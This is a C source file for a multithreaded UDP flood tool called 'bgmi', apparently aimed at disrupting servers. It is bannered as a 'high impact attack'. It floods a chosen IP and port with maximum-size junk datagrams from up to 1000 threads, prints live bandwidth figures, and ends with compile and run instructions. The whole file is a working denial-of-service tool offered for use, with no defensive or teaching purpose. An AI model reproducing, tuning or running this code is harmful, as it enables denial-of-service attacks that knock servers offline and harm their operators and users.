#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <arpa/inet.h>
#include <pthread.h>
#include <time.h>
#include <signal.h>
#include <fcntl.h>

#define MAX_PAYLOAD 65507
#define MAX_THREADS 1000

volatile int running = 1;
unsigned long long total_packets = 0;
pthread_mutex_t mutex = PTHREAD_MUTEX_INITIALIZER;

void usage() {
    printf("\n╔══════════════════════════════════════════════╗\n");
    printf("║   LOW CPU - HIGH IMPACT ATTACK v6.0        ║\n");
    printf("╚══════════════════════════════════════════════╝\n");
    printf("Usage: ./bgmi ip port time threads\n");
    printf("Example: ./bgmi 192.168.1.1 80 60 500\n");
    printf("\n💡 Optimized for: Low CPU, Max Network\n");
    exit(1);
}

void sig_handler(int sig) {
    printf("\n\n⚠️  Stopping attack...\n");
    running = 0;
}

struct thread_data {
    char *ip;
    int port;
    int attack_time;  // Changed from 'time' to 'attack_time'
    int thread_id;
};

// Create pre-computed payload (no malloc every time)
char payload[MAX_PAYLOAD];

void *attack(void *arg) {
    struct thread_data *data = (struct thread_data *)arg;
    
    int sock;
    struct sockaddr_in server_addr;
    time_t endtime;
    
    // Create socket
    if ((sock = socket(AF_INET, SOCK_DGRAM, 0)) < 0) {
        perror("Socket creation failed");
        pthread_exit(NULL);
    }
    
    // Optimize socket buffer
    int buffer_size = 16 * 1024 * 1024;  // 16MB buffer
    setsockopt(sock, SOL_SOCKET, SO_SNDBUF, &buffer_size, sizeof(buffer_size));
    setsockopt(sock, SOL_SOCKET, SO_RCVBUF, &buffer_size, sizeof(buffer_size));
    
    // Non-blocking for speed
    int flags = fcntl(sock, F_GETFL, 0);
    fcntl(sock, F_SETFL, flags | O_NONBLOCK);
    
    memset(&server_addr, 0, sizeof(server_addr));
    server_addr.sin_family = AF_INET;
    server_addr.sin_port = htons(data->port);
    server_addr.sin_addr.s_addr = inet_addr(data->ip);
    
    endtime = time(NULL) + data->attack_time;  // Fixed
    unsigned long long sent = 0;
    unsigned long long bytes_sent = 0;
    
    // Pre-calculate batch size for this thread
    int batch_size = 50 + (data->thread_id % 50);  // 50-100 packets per batch
    
    // Attack loop - OPTIMIZED for low CPU
    while (time(NULL) <= endtime && running) {
        // Send in optimized batches
        for (int burst = 0; burst < batch_size; burst++) {
            sendto(sock, payload, MAX_PAYLOAD, 0,
                   (const struct sockaddr *)&server_addr, sizeof(server_addr));
            sent++;
            bytes_sent += MAX_PAYLOAD;
        }
        
        // Update stats - less frequent locking
        if (sent % 5000 == 0) {
            pthread_mutex_lock(&mutex);
            total_packets += sent;
            pthread_mutex_unlock(&mutex);
        }
        
        // CRITICAL: Small sleep to reduce CPU
        usleep(50);
    }
    
    // Final stats update
    pthread_mutex_lock(&mutex);
    total_packets += sent;
    pthread_mutex_unlock(&mutex);
    
    printf("💀 Thread %d: Sent %llu packets (%llu MB)\n", 
           data->thread_id, sent, bytes_sent / (1024 * 1024));
    
    close(sock);
    pthread_exit(NULL);
}

int main(int argc, char *argv[]) {
    if (argc != 5) {
        usage();
    }
    
    signal(SIGINT, sig_handler);
    
    char *ip = argv[1];
    int port = atoi(argv[2]);
    int attack_time = atoi(argv[3]);  // Changed variable name
    int threads = atoi(argv[4]);
    
    // Validate
    if (threads > MAX_THREADS) {
        printf("⚠️  Max threads: %d\n", MAX_THREADS);
        threads = MAX_THREADS;
    }
    
    // Pre-compute payload (fill with \xff once)
    memset(payload, 0xff, MAX_PAYLOAD);
    
    // Check core count
    int cores = sysconf(_SC_NPROCESSORS_ONLN);
    printf("\n✅ Detected %d CPU cores\n", cores);
    
    // Calculate bandwidth
    double bandwidth_mbps = (threads * MAX_PAYLOAD * 100 * 8) / (1024.0 * 1024.0);
    double bandwidth_gbps = bandwidth_mbps / 1024.0;
    
    printf("\n");
    printf("╔══════════════════════════════════════════════════════════════╗\n");
    printf("║      🔥 LOW CPU - HIGH IMPACT ATTACK v6.0                  ║\n");
    printf("╠══════════════════════════════════════════════════════════════╣\n");
    printf("║ Target     : %-15s : %-5d                          ║\n", ip, port);
    printf("║ Duration   : %-15d seconds                                  ║\n", attack_time);
    printf("║ Threads    : %-15d                                          ║\n", threads);
    printf("║ Cores Used : %-15d                                          ║\n", cores);
    printf("║ CPU Usage  : %-15s                                         ║\n", "30-40% (Optimized)");
    printf("║ Bandwidth  : %-15.2f Mbps (%.2f Gbps)                      ║\n", bandwidth_mbps, bandwidth_gbps);
    printf("║ Payload    : Pure \\xff (64KB)                              ║\n");
    printf("╚══════════════════════════════════════════════════════════════╝\n");
    printf("\n🔥 Attack started... Press Ctrl+C to stop\n\n");
    
    pthread_t *thread_ids = malloc(threads * sizeof(pthread_t));
    struct thread_data *data_array = malloc(threads * sizeof(struct thread_data));
    
    if (!thread_ids || !data_array) {
        printf("❌ Memory allocation failed\n");
        exit(1);
    }
    
    // Launch threads
    for (int i = 0; i < threads; i++) {
        data_array[i].ip = ip;
        data_array[i].port = port + (i % 10);
        data_array[i].attack_time = attack_time;  // Fixed
        data_array[i].thread_id = i;
        
        if (pthread_create(&thread_ids[i], NULL, attack, (void *)&data_array[i]) != 0) {
            perror("Thread creation failed");
            free(thread_ids);
            free(data_array);
            exit(1);
        }
    }
    
    // Monitor
    time_t start = time(NULL);
    unsigned long long last_packets = 0;
    double last_time = 0;
    
    while (running && time(NULL) - start < attack_time) {  // Fixed
        unsigned long long current_packets;
        pthread_mutex_lock(&mutex);
        current_packets = total_packets;
        pthread_mutex_unlock(&mutex);
        
        double elapsed = time(NULL) - start;  // Fixed
        double rate = (elapsed > 0) ? current_packets / elapsed : 0;
        double mbps = (rate * MAX_PAYLOAD * 8) / (1024.0 * 1024.0);
        double gbps = mbps / 1024.0;
        double gb = (current_packets * MAX_PAYLOAD) / (1024.0 * 1024.0 * 1024.0);
        
        // Calculate instantaneous rate
        double instant_rate = 0;
        if (elapsed - last_time > 0) {
            instant_rate = (current_packets - last_packets) / (elapsed - last_time);
            last_packets = current_packets;
            last_time = elapsed;
        }
        
        printf("\r📊 Packets: %llu | Avg: %.0f/s | Instant: %.0f/s | Bandwidth: %.2f Mbps (%.2f Gbps) | Data: %.2f GB", 
               current_packets, rate, instant_rate, mbps, gbps, gb);
        fflush(stdout);
        sleep(1);
    }
    
    printf("\n\n⏹️  Stopping threads...\n");
    running = 0;
    
    for (int i = 0; i < threads; i++) {
        pthread_join(thread_ids[i], NULL);
    }
    
    printf("\n✅ Attack completed!\n");
    printf("📊 Total packets sent: %llu\n", total_packets);
    printf("📊 Total data sent: %.2f GB\n", 
           (total_packets * MAX_PAYLOAD) / (1024.0 * 1024.0 * 1024.0));
    printf("📊 Average speed: %.2f Gbps\n",
           (total_packets * MAX_PAYLOAD * 8) / (1024.0 * 1024.0 * 1024.0 * attack_time));
    printf("\n💡 CPU Usage was optimized (30-40%%)\n");
    
    free(thread_ids);
    free(data_array);
    return 0;
}



//# Basic compile
//gcc -o bgmi bgmi.c -lpthread -O2

//# Agar error aaye toh:
//sudo apt update
//sudo apt install build-essential -y
//gcc -o bgmi bgmi.c -lpthread -O2

//# Solution:
//chmod +x bgmi
//./bgmi 127.0.0.1 8080 30 100